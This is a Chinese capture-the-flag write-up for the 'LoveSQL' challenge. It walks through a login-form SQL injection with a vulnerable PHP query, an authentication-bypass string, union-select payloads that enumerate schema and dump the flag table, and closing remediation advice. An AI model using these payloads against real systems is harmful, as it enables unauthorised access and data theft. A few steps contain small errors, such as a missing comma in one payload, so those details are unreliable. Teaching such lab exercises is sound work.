# [极客大挑战 2019] LoveSQL 题解

## 一、题目概述

题目是一个登录框，提交账号密码后跳转到 `check.php`，由 `username`、`password` 两个 GET 参数接收。后端把用户名直接拼接进 SQL 查询，没有做过滤或参数化，属于一道典型的 **MySQL 字符型联合查询注入**题。

## 二、漏洞原理

### 1. 注入成因

后端逻辑大致如下（还原，非题目源码）：

```php
<?php
$username = $_GET['username'];
$password = $_GET['password'];

$sql = "SELECT * FROM users WHERE username='$username' AND password='$password'";
$result = mysqli_query($conn, $sql);
// 查询成功后回显 Hello <username>、Your password is '<password>'
```

用户输入的 `username` 被**直接字符串拼接**进 SQL 语句，没有使用预编译参数，也没有转义单引号。当输入包含单引号时，就可以改变原 SQL 的语法结构，追加自己的查询逻辑。

### 2. 字符型注入的闭合方式

原语句中用户名被单引号包裹：

```sql
SELECT * FROM users WHERE username='$username' AND password='$password'
```

在 `username` 中输入 `1' union select ... #` 后，实际执行的 SQL 变成：

```sql
SELECT * FROM users WHERE username='1' union select 1,2,3#' AND password='1'
```

- `1'`：闭合前面的单引号，让字符串提前结束；
- `union select ...`：追加一条联合查询；
- `#`：注释掉后面的 `AND password='...'`，避免语法报错。

### 3. 联合查询注入的通用流程

联合注入（`union select`）需要先对齐列数，再利用页面回显位把查询结果带出来，标准流程为：

```text
判断注入点 → order by 确定字段数 → union select 找回显位
→ 爆库名 database() → 爆表名 information_schema.tables
→ 爆列名 information_schema.columns → 查目标表数据
```

## 三、复现步骤


### 1. 确认注入点

先随便输入账号密码登录，观察页面行为。

在用户名处输入万能凭据测试闭合：

```text
username=admin' or '1'='1#
password=1
```

或更直接地：

```text
username=1'#
password=1
```

页面能够绕过登录、进入回显页面，说明：

- 注入点在 `username`；
- 是**单引号包裹的字符型注入**；
- `#` 可以成功注释后续语句。


### 2. 用 union select 定位回显位

列数对齐后，用 `union select` 填入占位数字，观察页面哪些位置会显示查询结果：

```text
1' union select 1,2,3#
```

页面回显大致为：

```text
Login Success!

Hello 2!
Your password is '3'
```

可以看到：**第 2 列显示在 `Hello` 后面，第 3 列显示在 `Your password is` 后面**，第 1 列不在页面上输出。后续把要查询的内容放到第 2、3 位即可。

### 3. 爆当前数据库名

把第 2 位替换成 `database()`，第 3 位用 `version()` 顺带看数据库版本：

```text
1' union select 1,database()3#
```

回显：

```text
Hello geek!
Your password is '3'
```

得到当前数据库名为 **`geek`**。

### 4. 爆表名

查询 `information_schema.tables`，从 `table_name` 中取当前库（`table_schema=database()`）下的所有表名，用 `group_concat()` 把多行合并到一个回显位：

```text
1' union select 1,2,group_concat(table_name) from information_schema.tables where table_schema=database()#
```

回显：

```text
Hello geekuser,l0ve1ysq1!
Your password is '3'
```

得到两张表：

- `geekuser`：普通用户表；
- `l0ve1ysq1`：flag 所在表。

### 5. 爆列名

先看 `l0ve1ysq1` 表有哪些字段：

```text
1' union select 1,2,group_concat(column_name) from information_schema.columns where table_schema=database() and table_name='l0ve1ysq1'#
```

回显：

```text
id,username,password
```


### 6. 查目标表数据

直接从 `l0ve1ysq1` 表中取出字段内容：

```text
1' union select 1,2,group_concat(username,0x3a,password) from l0ve1ysq1#
```
```
1' union select 1,2,password from l0ve1ysq1 limit 15,1#
```
查看源代码可知：

```text
CTF2{f63f2f64-8709-47f4-8308-cbb15054c438}
```

## 四、关键知识点与易错点

### 1. 常用 information_schema 查表语句对照

| 目的 | 查询对象 | 关键字段 |
|---|---|---|
| 爆表名 | `information_schema.tables` | `table_schema`（库名）、`table_name`（表名） |
| 爆列名 | `information_schema.columns` | `table_name`（表名）、`column_name`（列名） |
| 爆当前库 | 函数 `database()` | — |
| 爆版本 | 函数 `version()` | — |

### 2. `group_concat()` 的作用

默认情况下联合查询一行只显示一条记录；当结果有多行（多张表、多个字段）时，用：

```sql
group_concat(字段名)
```

可以把多行结果用逗号拼接成一个字符串，全部塞进同一个回显位，避免逐条翻页。

### 3. URL 传参时的符号编码

- `#` 在浏览器中是页面锚点标记，不会发给服务器，必须写成 `%23`；
- 空格可以写成 `+` 或 `%20`；
- 单引号 `'` 一般可直接传，必要时编码为 `%27`。

### 4. 本题容易踩的坑

1. **列数没对齐就 union**：`union select` 前后列数必须一致，否则报错；先 `order by` 确认列数。
2. **表名/列名拼写错误**：`l0ve1ysq1` 含字母 `l` 和数字 `0`，注意区分。
3. **只看页面不看源码**：flag 可能被页面样式截断，完整内容在 HTML 源码里。
4. **回显位判断错误**：本题只有第 2、3 列回显，查询内容要放到这两个位置，放到第 1 列看不到。
5. **密码参数无关紧要**：注入语句已被 `#` 注释，`password` 留空或随便填都可以；但要注意后端若对空参数做判断，填一个非空值更稳妥。

## 五、防御与总结

### 漏洞成因

- 用户名、密码直接拼接进 SQL 语句，未使用预编译语句；
- 未对单引号等 SQL 特殊字符做转义；
- 数据库账号权限过大，可读取 `information_schema` 及全部业务表。

### 修复建议

1. **使用预编译参数化查询**：用 `mysqli` 预处理语句或 PDO 占位符 `?` / `:name`，把 SQL 结构和数据分开，从根本上杜绝注入；
2. **最小权限数据库账号**：Web 连接账号只授予业务必需的库表权限，禁止读取元数据库和无关表；
3. **输入校验**：对用户名等格式做白名单校验，限制允许的字符范围；
4. **不要把敏感数据放在可被注入读取的业务表中**：flag、密钥等应放在 Web 不可直接访问的配置或环境变量中，并做好访问隔离。

